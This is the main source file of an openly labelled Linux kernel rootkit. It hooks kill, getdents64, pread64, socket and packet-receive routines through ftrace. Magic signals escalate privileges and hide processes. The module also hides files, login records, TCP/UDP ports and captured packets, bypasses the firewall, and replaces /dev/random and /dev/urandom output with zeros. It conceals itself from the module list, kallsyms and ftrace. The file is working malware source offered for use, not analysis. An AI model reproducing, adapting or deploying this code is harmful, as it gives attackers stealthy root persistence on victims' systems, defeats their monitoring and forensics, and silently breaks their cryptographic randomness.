#include <linux/init.h>
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/types.h>
#include <linux/string.h>
#include <linux/uaccess.h>
#include <linux/dirent.h>
#include <linux/namei.h>
#include <linux/threads.h>
#include <linux/file.h>
#include <linux/filter.h>
#include <linux/ftrace.h>
#include <net/sock.h>
#include <net/tcp.h>
#include "capabilities/privilege.h"
#include "capabilities/unloading.h"
#include "capabilities/fw_bypass.h"
#include "capabilities/hiding/dentry.h"
#include "capabilities/hiding/login.h"
#include "hook.h"
#include "module.h"
#include "state.h"
#include "utils.h"
#include "policy.h"
#include "config.h"

#ifndef ROOTI_DEBUG_SHOWME
#include "capabilities/hiding/module.h"
#endif

#ifdef ROOTI_CONFIG_PCAP_FILTER_METHOD_BPF
#include "capabilities/hiding/net.h"
#endif

MODULE_LICENSE("GPL");
MODULE_AUTHOR("Omri Ben Zikri");
MODULE_DESCRIPTION("Very fun rootkit");
MODULE_VERSION("1.0.0");
MODULE_INFO(intree, "Y");

// Unused signal numbers which can be used by the rootkit for its own purposes
enum rooti_signal {
    ROOTI_SIG_PROC_UNSTICK  = 60,
    ROOTI_SIG_PROC_STICK    = 61,
    ROOTI_SIG_PROC_UNHIDE   = 62,
    ROOTI_SIG_PROC_HIDE     = 63,
    ROOTI_SIG_PROC_PE       = 64
};

struct inode *utmp_inode;
struct inode *proc_inode;

static LIST_HEAD(rooti_sticky_pids);

static asmlinkage long (*orig_kill)(const struct pt_regs *regs);
static asmlinkage long (*orig_pread64)(const struct pt_regs *regs);
static asmlinkage long (*orig_getdents64)(const struct pt_regs *regs);

static int (*orig_tcp4_seq_show)(struct seq_file *seq, void *v);
static int (*orig_udp4_seq_show)(struct seq_file *seq, void *v);

#ifndef ROOTI_CONFIG_PCAP_FILTER_METHOD_BPF
static int (*orig_packet_rcv)(struct sk_buff *skb, struct net_device *dev,
                              struct packet_type *pt, struct net_device *orig_dev);
static int (*orig_tpacket_rcv)(struct sk_buff *skb, struct net_device *dev,
                               struct packet_type *pt, struct net_device *orig_dev);
#else
static asmlinkage long (*orig_socket)(const struct pt_regs *regs);
static asmlinkage long (*orig_setsockopt)(const struct pt_regs *regs);
#endif

static ssize_t (*orig_random_read_iter)(struct kiocb *kiocb, struct iov_iter *iter);
static ssize_t (*orig_urandom_read_iter)(struct kiocb *kiocb, struct iov_iter *iter);
static void (*orig_do_exit)(long code);

#ifndef ROOTI_DEBUG_SHOWME
static int (*orig_kallsyms_seq_show)(struct seq_file *m, void *p);
static int (*orig_ftrace_seq_show)(struct seq_file *m, void *v);
#endif

static asmlinkage long hook_kill(const struct pt_regs *regs)
{
    int sig = regs->si;

    switch (sig)
    {
    case ROOTI_SIG_PROC_PE:
        return rooti_elevate_privilege();
    case ROOTI_SIG_PROC_HIDE:
        return rooti_pid_add(&rooti_hidden_pids, current->pid);
    case ROOTI_SIG_PROC_UNHIDE:
        rooti_pid_delete(&rooti_hidden_pids, current->pid);
        return 0;
    case ROOTI_SIG_PROC_STICK:
        return rooti_pid_add(&rooti_sticky_pids, current->pid);
    case ROOTI_SIG_PROC_UNSTICK:
        rooti_pid_delete(&rooti_sticky_pids, current->pid);
        return 0;
    default:
        return orig_kill(regs);
    }
}

static asmlinkage long hook_pread64(const struct pt_regs *regs) {
    int fd = regs->di;
    char *user_buf = (char *)regs->si;
    size_t count = regs->dx;
    struct file *file;

    size_t nread = orig_pread64(regs);
    if (nread < 0)
        return nread;

    file = fget(fd);
    if (file == NULL) {
        ROOTI_DEBUG("fget() failed");
        return nread;
    }

    if (file->f_inode == utmp_inode)
        rooti_hide_login_entry(user_buf, count);

    fput(file);
    return nread;
}

static asmlinkage long hook_getdents64(const struct pt_regs *regs)
{
    int fd = regs->di;
    struct linux_dirent64 *user_buf = (struct linux_dirent64 *)regs->si;
    struct file *file;
    int ret;

    int nread = orig_getdents64(regs);
    if (nread < 0)
        return nread;

    file = fget(fd);
    if (file == NULL) {
        ROOTI_DEBUG("fget() failed");
        return nread;
    }

    ret = rooti_hide_dir_entries(user_buf, nread, file->f_inode == proc_inode);

    fput(file);
    return ret;
}

static int hook_tcp4_seq_show(struct seq_file *seq, void *v)
{
    struct sock *socket = v;

    if (socket == SEQ_START_TOKEN)
        return orig_tcp4_seq_show(seq, v);

    for (int i = 0; i < rooti_config.hidden_tcp_ports_len; i++) {
        if (rooti_config.hidden_tcp_ports[i] == socket->sk_num) {
            return 0;
        }
    }

    return orig_tcp4_seq_show(seq, v);
}

static int hook_udp4_seq_show(struct seq_file *seq, void *v)
{
    struct sock *socket = v;

    if (socket == SEQ_START_TOKEN)
       return orig_udp4_seq_show(seq, v);

    for (int i = 0; i < rooti_config.hidden_udp_ports_len; i++) {
        if (rooti_config.hidden_udp_ports[i] == socket->sk_num) {
            return 0;
        }
    }

    return orig_udp4_seq_show(seq, v);
}

#ifndef ROOTI_CONFIG_PCAP_FILTER_METHOD_BPF

static int hook_packet_rcv(struct sk_buff *skb, struct net_device *dev,
                           struct packet_type *pt, struct net_device *orig_dev)
{
    enum rooti_net_rule_action action;
    rooti_match_packet(skb, &rooti_config.pcap_policy, &action);

    switch (action)
    {
    case ROOTI_PACKET_DROP:
        kfree_skb(skb);
        return 0;
    case ROOTI_PACKET_ACCEPT:
        return orig_packet_rcv(skb, dev, pt, orig_dev);
    default:
        BUG();
    }
}

static int hook_tpacket_rcv(struct sk_buff *skb, struct net_device *dev,
                           struct packet_type *pt, struct net_device *orig_dev)
{
    enum rooti_net_rule_action action;
    rooti_match_packet(skb, &rooti_config.pcap_policy, &action);

    switch (action)
    {
    case ROOTI_PACKET_DROP:
        kfree_skb(skb);
        return 0;
    case ROOTI_PACKET_ACCEPT:
        return orig_tpacket_rcv(skb, dev, pt, orig_dev);
    default:
        BUG();
    }
}

#else

static asmlinkage long hook_socket(const struct pt_regs *regs)
{
    struct file *file;
    struct socket *sock;
    int family = regs->di;
    int fd;
    int err;

    fd = orig_socket(regs);
    if (fd == -1 || family != AF_PACKET) {
        return fd;
    }

    file = fget(fd);
    if (file == NULL) {
        ROOTI_DEBUG("fget() failed");
        goto out_file_from_fd;
    }

    sock = sock_from_file(file);
    if (sock == NULL) {
        ROOTI_DEBUG("sock_from_file() failed");
        goto out_sock_from_file;
    }

    lock_sock(sock->sk);

    err = rooti_overwrite_packet_filter(sock->sk);
    if (err) {
        ROOTI_DEBUG("rooti_overwrite_packet_filter() failed: %d", err);
        goto out_overwrite_filter;
    }

out_overwrite_filter:
    release_sock(sock->sk);
out_sock_from_file:
    fput(file);
out_file_from_fd:
    return fd;
}

static asmlinkage long hook_setsockopt(const struct pt_regs *regs)
{
    struct file *file;
    struct socket *sock;
    struct sock_fprog user_fprog;

    int fd = regs->di;
    int optname = regs->dx;
    int optlen = regs->r8;
    sockptr_t optval = USER_SOCKPTR((char __user *)regs->r10);
    int err;

    err = orig_setsockopt(regs);
    if (err) {
        return err;
    }

    file = fget(fd);
    if (file == NULL) {
        ROOTI_DEBUG("fget() failed");
        goto out_file_from_fd;
    }

    sock = sock_from_file(file);
    if (sock == NULL) {
        ROOTI_DEBUG("sock_from_file() failed");
        goto out_sock_from_file;
    }

    lock_sock(sock->sk);

    switch (optname)
    {
    case SO_ATTACH_FILTER:
        err = copy_bpf_fprog_from_user(&user_fprog, optval, optlen);
        if (err) {
            ROOTI_DEBUG("copy_bpf_fprog_from_user() failed: %d", err);
            goto out_attach_detach;
        }

        err = rooti_inject_packet_filter(sock->sk, &user_fprog);
        if (err) {
            ROOTI_DEBUG("rooti_inject_packet_filter() failed: %d", err);
            goto out_attach_detach;
        }
        break;

    case SO_DETACH_FILTER:
        rooti_overwrite_packet_filter(sock->sk);
        break;

    default:
        break;
    }

out_attach_detach:
    release_sock(sock->sk);
out_sock_from_file:
    fput(file);
out_file_from_fd:
    return 0;
}

#endif

// Should really be flagged as noreturn but that raises an objtool warning
static void hook_do_exit(long code)
{
    bool should_unload = rooti_pid_exists(&rooti_sticky_pids, current->pid);
    rooti_pid_delete(&rooti_hidden_pids, current->pid);
    rooti_pid_delete(&rooti_sticky_pids, current->pid);

    if (should_unload)
        rooti_self_destruct();

    orig_do_exit(code);
}

static ssize_t hook_random_read_iter(struct kiocb *kiocb, struct iov_iter *iter)
{
    int ret;
    size_t len = iov_iter_count(iter);
    char *kernel_buf = kzalloc(len, GFP_KERNEL);
    if (kernel_buf == NULL) {
        ROOTI_DEBUG("failed to allocate memory");
        return -ENOMEM;
    }

    ret = copy_to_iter(kernel_buf, len, iter);
    if (ret == 0) {
        ROOTI_DEBUG("copy_to_iter() failed: %d", ret);
        kfree(kernel_buf);
        return -EFAULT;
    }

    kfree(kernel_buf);
    return len;
}

#ifndef ROOTI_DEBUG_SHOWME
static int hook_kallsyms_seq_show(struct seq_file *m, void *p)
{
    // Copied from kernel
    struct kallsym_iter {
    	loff_t pos;
    	loff_t pos_mod_end;
    	loff_t pos_ftrace_mod_end;
    	loff_t pos_bpf_end;
    	unsigned long value;
    	unsigned int nameoff;
    	char type;
    	char name[KSYM_NAME_LEN];
    	char module_name[MODULE_NAME_LEN];
    	int exported;
    	int show_value;
    };

    struct kallsym_iter *iter = m->private;

    if (iter->module_name[0] &&
        strncmp(iter->module_name, THIS_MODULE->name, MODULE_NAME_LEN) == 0) {
            return 0;
    }

    return orig_kallsyms_seq_show(m, p);
}

static int hook_ftrace_seq_show(struct seq_file *m, void *v)
{
    // Copied from kernel
    struct ftrace_iterator {
    	loff_t				        pos;
    	loff_t				        func_pos;
    	loff_t				        mod_pos;
    	struct ftrace_page		    *pg;
    	struct dyn_ftrace		    *func;
    	struct ftrace_func_probe	*probe;
    	struct ftrace_func_entry	*probe_entry;
    	struct trace_parser {
           	bool		cont;
           	char		*buffer;
           	unsigned	idx;
           	unsigned	size;
        }		                    parser;
    	struct ftrace_hash		    *hash;
    	struct ftrace_ops		    *ops;
    	struct trace_array		    *tr;
    	struct list_head		    *mod_list;
    	int				            pidx;
    	int				            idx;
    	unsigned			        flags;
    };

    struct ftrace_iterator *iter = m->private;
    struct dyn_ftrace *rec = iter->func;

    if (!rec)
        return orig_ftrace_seq_show(m, v);

    if (within_module(rec->ip, THIS_MODULE))
        return 0;

    if (iter->flags & (FTRACE_ITER_ENABLED | FTRACE_ITER_TOUCHED) &&
        rooti_hook_exists_for_addr(rec->ip))
            return 0;

    if (iter->flags & FTRACE_ITER_TOUCHED &&
        rec->ip == (unsigned long)rooti_syms.kallsyms_lookup_name) {
        return 0;
    }

    return orig_ftrace_seq_show(m, v);
}
#endif

struct rooti_hook rooti_hooks[] = {
    ROOTI_HOOK(ROOTI_SYSCALL_NAME("sys_kill"), hook_kill, &orig_kill),
    ROOTI_HOOK(ROOTI_SYSCALL_NAME("sys_pread64"), hook_pread64, &orig_pread64),
    ROOTI_HOOK(ROOTI_SYSCALL_NAME("sys_getdents64"), hook_getdents64, &orig_getdents64),
    ROOTI_HOOK("tcp4_seq_show", hook_tcp4_seq_show, &orig_tcp4_seq_show),
    ROOTI_HOOK("udp4_seq_show", hook_udp4_seq_show, &orig_udp4_seq_show),
#ifndef ROOTI_CONFIG_PCAP_FILTER_METHOD_BPF
    ROOTI_HOOK("packet_rcv", hook_packet_rcv, &orig_packet_rcv),
    ROOTI_HOOK("tpacket_rcv", hook_tpacket_rcv, &orig_tpacket_rcv),
#else
    ROOTI_HOOK(ROOTI_SYSCALL_NAME("sys_socket"), hook_socket, &orig_socket),
    ROOTI_HOOK(ROOTI_SYSCALL_NAME("sys_setsockopt"), hook_setsockopt, &orig_setsockopt),
#endif
    ROOTI_HOOK("do_exit", hook_do_exit, &orig_do_exit),
    ROOTI_HOOK("random_read_iter", hook_random_read_iter, &orig_random_read_iter),
    ROOTI_HOOK("urandom_read_iter", hook_random_read_iter, &orig_urandom_read_iter)
};

struct rooti_module rooti_modules[] = {};

static int __init rooti_init(void)
{
    int err;
    struct path path;

    err = kern_path("/var/run/utmp", LOOKUP_FOLLOW, &path);
    if (err) {
        ROOTI_DEBUG("kern_path() failed: %d", err);
        return err;
    }
    utmp_inode = path.dentry->d_inode;

    err = kern_path("/proc", LOOKUP_FOLLOW, &path);
    if (err) {
        ROOTI_DEBUG("kern_path() failed: %d", err);
        return err;
    }
    proc_inode = path.dentry->d_inode;

    err = rooti_syms_resolve();
    if (err) {
        ROOTI_DEBUG("rooti_syms_resolve() failed: %d", err);
        return err;
    }

    err = rooti_modules_load(rooti_modules, ARRAY_SIZE(rooti_modules));
    if (err) {
        ROOTI_DEBUG("rooti_modules_load() failed: %d", err);
        return err;
    }

    err = rooti_hooks_install(rooti_hooks, ARRAY_SIZE(rooti_hooks));
    if (err) {
        ROOTI_DEBUG("rooti_hooks_install() failed: %d", err);
        goto error_install_func_hooks;
    }

    err = rooti_install_fw_bypass_hooks();
    if (err) {
        ROOTI_DEBUG("rooti_install_fw_bypass_hooks() failed: %d", err);
        goto error_install_fw_hooks;
    }

#ifndef ROOTI_DEBUG_SHOWME
    rooti_hideme();

    orig_kallsyms_seq_show = rooti_syms.kallsyms_op->show;
    orig_ftrace_seq_show = rooti_syms.show_ftrace_seq_ops->show;

    rooti_memory_protect();
    rooti_syms.kallsyms_op->show = hook_kallsyms_seq_show;
    rooti_syms.show_ftrace_seq_ops->show = hook_ftrace_seq_show;
    rooti_memory_protect();
#endif

    ROOTI_DEBUG("init");

    return 0;

error_install_fw_hooks:
    rooti_hooks_uninstall(rooti_hooks, ARRAY_SIZE(rooti_hooks));
error_install_func_hooks:
    rooti_modules_unload(rooti_modules, ARRAY_SIZE(rooti_modules));
    return err;
}

static void __exit rooti_exit(void)
{
#ifndef ROOTI_DEBUG_SHOWME
    rooti_memory_protect();
    rooti_syms.kallsyms_op->show = orig_kallsyms_seq_show;
    rooti_syms.show_ftrace_seq_ops->show = orig_ftrace_seq_show;
    rooti_memory_protect();
#endif

    rooti_uninstall_fw_bypass_hooks();
    rooti_hooks_uninstall(rooti_hooks, ARRAY_SIZE(rooti_hooks));
    rooti_modules_unload(rooti_modules, ARRAY_SIZE(rooti_modules));

    // Release any remaining records
    rooti_pid_clear(&rooti_hidden_pids);
    rooti_pid_clear(&rooti_sticky_pids);

    ROOTI_DEBUG("exit");
}

module_init(rooti_init);
module_exit(rooti_exit);
